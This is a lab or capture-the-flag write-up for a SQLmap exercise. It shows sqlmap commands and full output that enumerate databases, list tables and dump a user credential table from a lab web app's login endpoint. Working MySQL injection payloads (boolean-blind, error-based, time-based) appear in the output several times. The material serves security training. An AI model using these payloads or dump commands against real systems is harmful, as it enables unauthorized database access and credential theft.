# SQLmap



### Task 4: Practical Exercise 

The web app had a login page that was hosted at http://10.67.135.165/ai/login. 
Lab Machine (target): 10.67.135.165. Note: any <a href="https://docs.netgate.com/pfsense/en/latest/network/addresses.html" target="_blank">10.x.x.x</a> IPv4 address refers to common internal IP ranges that are reused & not unique. 

Obtained via Firefox Developer Tools, after submitting form: 

    http://10.67.135.165/ai/includes/user_login?email=test@test.com&password=test


#### Q: How many databases are available in this web application?
A: 6


```bash
sqlmap -u 'http://10.67.135.165/ai/includes/user_login?email=test@test.com&password=test' --dbs --length=5 

#... 

sqlmap identified the following injection point(s) with a total of 964 HTTP(s) requests:
---
Parameter: email (GET)

    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause (subquery - comment)
    Payload: email=test@test.com' AND 3278=(SELECT (CASE WHEN (3278=3278) THEN 3278 ELSE (SELECT 4741 UNION SELECT 7734) END))-- AmDs&password=test

    Type: error-based
    Title: MySQL >= 5.0 OR error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)
    Payload: email=test@test.com' OR (SELECT 7545 FROM(SELECT COUNT(*),CONCAT(0x716b767171,(SELECT (ELT(7545=7545,1))),0x71767a7071,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a)-- dWSC&password=test

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: email=test@test.com' AND (SELECT 4816 FROM (SELECT(SLEEP(5)))LOud)-- ITTs&password=test
---
[05:28:05] [INFO] the back-end DBMS is MySQL
[05:28:05] [CRITICAL] unable to connect to the target URL ('Broken pipe'). sqlmap is going to retry the request(s)
web application technology: Apache 2.4.53
back-end DBMS: MySQL >= 5.0 (MariaDB fork)
[05:28:05] [INFO] fetching database names
[05:28:05] [INFO] retrieved: 'information_schema'
[05:28:05] [INFO] retrieved: 'ai'
[05:28:05] [INFO] retrieved: 'mysql'
[05:28:05] [INFO] retrieved: 'performance_schema'
[05:28:05] [INFO] retrieved: 'phpmyadmin'
[05:28:05] [INFO] retrieved: 'test'
available databases [6]:
[*] ai
[*] information_schema
[*] mysql
[*] performance_schema
[*] phpmyadmin
[*] test

[05:28:05] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/10.67.135.165'
[05:28:05] [WARNING] your sqlmap version is outdated

[*] ending @ 05:28:05 /2026-12-15/
```
<br />


#### Q: What is the name of the table available in the "ai" database?
A: user

```bash 
sqlmap -u 'http://10.67.135.165/ai/includes/user_login?email=test@test.com&password=test' -D ai --tables 
#..

sqlmap resumed the following injection point(s) from stored session:
---
Parameter: email (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause (subquery - comment)
    Payload: email=test@test.com' AND 3278=(SELECT (CASE WHEN (3278=3278) THEN 3278 ELSE (SELECT 4741 UNION SELECT 7734) END))-- AmDs&password=test

    Type: error-based
    Title: MySQL >= 5.0 OR error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)
    Payload: email=test@test.com' OR (SELECT 7545 FROM(SELECT COUNT(*),CONCAT(0x716b767171,(SELECT (ELT(7545=7545,1))),0x71767a7071,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a)-- dWSC&password=test

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: email=test@test.com' AND (SELECT 4816 FROM (SELECT(SLEEP(5)))LOud)-- ITTs&password=test
---
[05:36:13] [INFO] the back-end DBMS is MySQL
web application technology: Apache 2.4.53
back-end DBMS: MySQL >= 5.0 (MariaDB fork)
[05:36:13] [INFO] fetching tables for database: 'ai'
[05:36:13] [INFO] retrieved: 'user'
Database: ai
[1 table]
+------+
| user |
+------+

[05:36:13] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/10.67.135.165'
[05:36:13] [WARNING] your sqlmap version is outdated

[*] ending @ 05:36:13 /2026-12-15/

```
<br />


#### Q: What is the password of the email test@chatai.com?
A: ********

```bash 
sqlmap -u 'http://10.67.135.165/ai/includes/user_login?email=test@test.com&password=test' -D ai -T user --dump 

#...

sqlmap resumed the following injection point(s) from stored session:
---
Parameter: email (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause (subquery - comment)
    Payload: email=test@test.com' AND 3278=(SELECT (CASE WHEN (3278=3278) THEN 3278 ELSE (SELECT 4741 UNION SELECT 7734) END))-- AmDs&password=test

    Type: error-based
    Title: MySQL >= 5.0 OR error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)
    Payload: email=test@test.com' OR (SELECT 7545 FROM(SELECT COUNT(*),CONCAT(0x716b767171,(SELECT (ELT(7545=7545,1))),0x71767a7071,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a)-- dWSC&password=test

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: email=test@test.com' AND (SELECT 4816 FROM (SELECT(SLEEP(5)))LOud)-- ITTs&password=test
---
[05:40:14] [INFO] the back-end DBMS is MySQL
web application technology: Apache 2.4.53
back-end DBMS: MySQL >= 5.0 (MariaDB fork)
[05:40:14] [INFO] fetching columns for table 'user' in database 'ai'
[05:40:15] [INFO] retrieved: 'id'
[05:40:15] [INFO] retrieved: 'int(11)'
[05:40:15] [INFO] retrieved: 'email'
[05:40:15] [INFO] retrieved: 'varchar(512)'
[05:40:15] [INFO] retrieved: 'password'
[05:40:15] [INFO] retrieved: 'varchar(512)'
[05:40:15] [INFO] retrieved: 'created'
[05:40:15] [INFO] retrieved: 'timestamp'
[05:40:15] [INFO] fetching entries for table 'user' in database 'ai'
[05:40:15] [INFO] retrieved: '2023-02-21 09:05:46'
[05:40:15] [INFO] retrieved: 'test@chatai.com'
[05:40:15] [INFO] retrieved: '1'
[05:40:15] [INFO] retrieved: '********'
Database: ai
Table: user
[1 entry]
+----+-----------------+---------------------+----------+
| id | email           | created             | password |
+----+-----------------+---------------------+----------+
| 1  | test@chatai.com | 2023-02-21 09:05:46 | ******** |
+----+-----------------+---------------------+----------+

[05:40:15] [INFO] table 'ai.`user`' dumped to CSV file '/root/.local/share/sqlmap/output/10.67.135.165/dump/ai/user.csv'
[05:40:15] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/10.67.135.165'
```




